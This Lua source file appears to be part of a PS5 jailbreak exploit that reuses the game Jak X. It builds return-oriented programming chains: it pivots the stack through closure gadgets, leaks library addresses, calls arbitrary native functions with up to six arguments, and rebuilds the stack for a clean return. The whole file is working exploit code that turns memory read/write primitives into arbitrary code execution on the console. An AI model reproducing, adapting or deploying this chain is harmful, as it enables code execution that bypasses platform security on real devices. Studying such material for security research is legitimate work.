-- Based on original code by gezine (Luac0re: https://github.com/Gezine/Luac0re), modified.
-- rop.lua — Jak X call_rop (cclosure context) + frame diagnostic.
-- luac0re's call_rop does NOT port over: it uses XCHG_RAX_RBP (0x7ea4) + SUB_RAX_RDX (0x41a2) for
-- RBP backup/restore, gadgets ABSENT in our eboot (verified with capstone). Here the clean-return
-- is rebuilt with the gadgets we HAVE: capture RBP (push rbp;pop rdi -> mov rax,rdi) + leave;ret.
--
-- Depends on:
--   global.lua  -> gadgets (POP_*, MOV_*, LEAVE_RET, LUA_PIVOT*, JMP_SELF, SCR_DIAG)
--   memory.lua  -> read64_unstable / write64_unstable / addrof  (r/w via FAKE_STRING/ADDROF)
--   setup_lua_primitives (C) -> call_rop_internal, STRING_BASE, LUA_PIVOT_RAX/SCRATCH
local function proc_arg(a)
    if a == nil then
        return 0
    elseif type(a) == "string" then
        return addrof(a) + 0x20
    else
        return a
    end
end

-- Sets up the cclosure pivot + trigger. The ROP chain must already be written in LUA_PIVOT_SCRATCH.
-- OUR LUA_PIVOT1 does `jmp [rax+0x50]` (luac0re: +0x48) -> LUA_PIVOT2 goes to cb+0x50.
-- LUA_PIVOT2 (`xchg [rax+7],esp; ret`) saves the old esp in [cb+7] and sets esp=LUA_PIVOT_SCRATCH.
CCLOSURE_CB = LUA_PIVOT_SCRATCH - 0x100000 -- control block; [cb+7] = entry esp after the pivot
local function fire()
    local cb = CCLOSURE_CB
    write64_unstable(cb, 0)
    write64_unstable(cb + 0x50, LUA_PIVOT2)
    write64_unstable(cb + 0x7, LUA_PIVOT_SCRATCH)
    write64_unstable(LUA_PIVOT_RAX, cb)
    call_rop_internal()
end

-- ============================================================================
-- DIAGNOSTIC: measures the cclosure frame (like leak_stack on the native side).
-- Captures RBP in SCR_DIAG and then HANGS (jmp$). NO crash -> the game freezes and ps5debug reads:
--   SCR_DIAG (0x8000336000)   = RBP of the cclosure frame (64-bit)
--   CCLOSURE_CB + 7           = entry esp (low 32; high = same as RBP, native stack 0x7..)
-- With RBP + esp we know where the return is -> we design the correct clean-return.
-- ============================================================================
function frame_diag()
    local i = 0
    local function push(v)
        write64_unstable(LUA_PIVOT_SCRATCH + i * 8, v);
        i = i + 1
    end
    push(POP_RAX_RET);
    push(0xC0DE0001)
    push(POP_RDI_RET);
    push(SCR_DIAG)
    push(MOV_DEREF_RDI_RAX_RET) -- [SCR_DIAG] = 0xC0DE0001  (MARKER: the chain HAS run)
    push(PUSH_RBP_POP_RDI) -- rdi = rbp
    push(MOV_RAX_RDI_RET) -- rax = rdi = rbp
    push(POP_RDI_RET);
    push(SCR_DIAG + 8)
    push(MOV_DEREF_RDI_RAX_RET) -- [SCR_DIAG+8] = rbp
    push(JMP_SELF) -- hang (freeze, no crash)
    fire()
    -- does not return (cclosure stuck in jmp$). Read via ps5debug:
    --   SCR_DIAG       = 0xC0DE0001 if the chain has run (cclosure pivot OK)
    --   SCR_DIAG+8     = RBP of the cclosure frame
    --   CCLOSURE_CB+7  = entry esp (low 32)
end

-- ============================================================================
-- call_rop v1 (for read64/write64): the read/write gadgets do NOT touch RBP, so RBP stays
-- the cclosure entry frame -> clean-return via leave;ret (= mov rsp,rbp; pop rbp; ret).
-- TO BE VALIDATED with frame_diag: if the cclosure return is not at [RBP+8], a different offset is needed.
-- ============================================================================
-- Setup (once) for the 6-argument path: heap scratch + sign-extend table + r9 leak gadget.
ROP6_SCRATCH = nil -- heap buffer: r9 byte at [S+0], SET_R8 internal read chain at [S+0x38]->S+0x40
ROP6_TABLE = nil -- eboot-relative slot (near RET): [table]=RET-table for the r9 gadget's continuation
LIBK_R9 = nil -- r9 sign-extend gadget in libkernel_sys (leaked)
local function ensure_rop6()
    if ROP6_SCRATCH then return end
    ROP6_SCRATCH = malloc(0x100)
    write64(ROP6_SCRATCH + 0x38, ROP6_SCRATCH + 0x40) -- chain for SET_R8_RSI's internal reads
    write64(ROP6_SCRATCH + 0x40, ROP6_SCRATCH + 0x40)
    ROP6_TABLE = LUA_PIVOT_SCRATCH + 0x800 -- beyond the ROP chain (at +0..~0x140)
    write64(ROP6_TABLE, (RET - ROP6_TABLE) & 0xFFFFFFFF) -- low32 = RET-table (movsxd rdi sign-extends -> RET)
    LIBK_R9 = (read64(EBOOT_BASE + LIBKSYS_LEAK_SLOT) - LIBKSYS_LEAK_OFF) +
                  LIBK_R9_GADGET_OFF
end

function call_rop(address, rax, arg1, arg2, arg3, arg4, arg5, arg6)
    local i = 0
    local function push(v)
        write64_unstable(LUA_PIVOT_SCRATCH + i * 8, v);
        i = i + 1
    end
    rax = rax or 0
    local need6 = (arg5 ~= nil) or (arg6 ~= nil)
    arg1 = proc_arg(arg1);
    arg2 = proc_arg(arg2);
    arg3 = proc_arg(arg3);
    arg4 = proc_arg(arg4)
    arg5 = proc_arg(arg5);
    arg6 = proc_arg(arg6)

    if need6 then
        ensure_rop6()
        -- 1) r9 = arg6 (FULL 64-bit): 'pop r9; jmp rbx' with rbx=RET, so after popping r9 it does
        -- jmp RET -> ret -> continues the chain. Clobbers rbx, but the VM does NOT need rbx preserved
        -- across the cclosure return (validated on HW: only r15=lua_State matters). Full-r9, not byte-limited.
        push(POP_RBX_RET);
        push(RET) -- rbx = RET gadget
        push(POP_R9_JMP_RBX);
        push(arg6) -- pop r9 = arg6 (full 64-bit) ; jmp rbx(=RET) -> ret -> continues
        -- 2) r8 = arg5 (via SET_R8_RSI, clean ret)
        push(POP_RSI_RET);
        push(arg5)
        push(POP_RDI_RET);
        push(ROP6_SCRATCH) -- rdi for SET_R8's internal read chain
        push(POP_RCX_RET);
        push(ROP6_SCRATCH + 0x80) -- writable rcx (does not touch the byte at [ROP6_SCRATCH])
        push(SET_R8_RSI) -- r8 = arg5 (clean ret)
        -- 3) keep R15 = LUA_STATE (defensive): the VM holds lua_State in r15 and dereferences it on the
        -- cclosure return. The new r9 path no longer clobbers r15, but we re-assert it to be safe.
        push(POP_R15_RET);
        push(LUA_STATE)
        -- STACK ALIGNMENT: the need6 block adds an ODD number of slots, which flips the
        -- callee entry RSP from the ABI-required (rsp+8)%16==0 to %16==0. A real function
        -- (poops main) then faults on its first movaps/movdqa. One RET-sled slot (transparent:
        -- ret -> next gadget) restores 16-byte alignment at the call. ≤4-arg path is already aligned.
        push(RET)
    end

    push(POP_RAX_RET);
    push(rax)
    push(POP_RDI_RET);
    push(arg1)
    push(POP_RSI_RET);
    push(arg2)
    push(POP_RDX_RET);
    push(arg3)
    push(POP_RCX_RET);
    push(arg4)
    push(address) -- call: gadget (mov rax,[rax] / mov[rdi],rax) or function
    push(POP_RDI_RET);
    push(STRING_BASE + 0x30)
    push(MOV_DEREF_RDI_RAX_RET) -- [STRING_BASE+0x30] = return value (rax)
    -- CLEAN-RETURN: rebuild the native entry rsp. The pivot's xchg saved the entry esp
    -- (low32) in [cb+7]; I re-read it (zero-extended) and OR 0x700000000 -> full native rsp.
    -- (same pattern as the native door1). Then I write it into the placeholder and POP_RSP loads it -> clean ret.
    push(POP_RAX_RET);
    push(CCLOSURE_CB + 7)
    push(MOV_RAX_DEREF_RAX_RET) -- rax = [cb+7] = esp (zero-extended, low32 of the EE stack)
    push(POP_RDX_RET);
    push(0x8000000000) -- EE-mirror mask (Runtime_EE thread: stack at 0x80..., NOT 0x7...)
    push(OR_RAX_RDX_RET) -- rax = esp | 0x8000000000 = native entry rsp (= rbp-0x48)
    local ph = i + 4
    push(POP_RDI_RET);
    push(LUA_PIVOT_SCRATCH + ph * 8)
    push(MOV_DEREF_RDI_RAX_RET) -- [placeholder] = entry rsp
    push(POP_RSP_RET)
    push(0) -- placeholder (overwritten at runtime); POP_RSP reads it -> ret
    fire()
    -- Function return (rax saved by the store-result into [STRING_BASE+0x30]). Like luac0re (line 133):
    -- it is call_rop ITSELF that returns, so func_wrap/read64 inherit the value.
    return read64_unstable(STRING_BASE + 0x30)
end
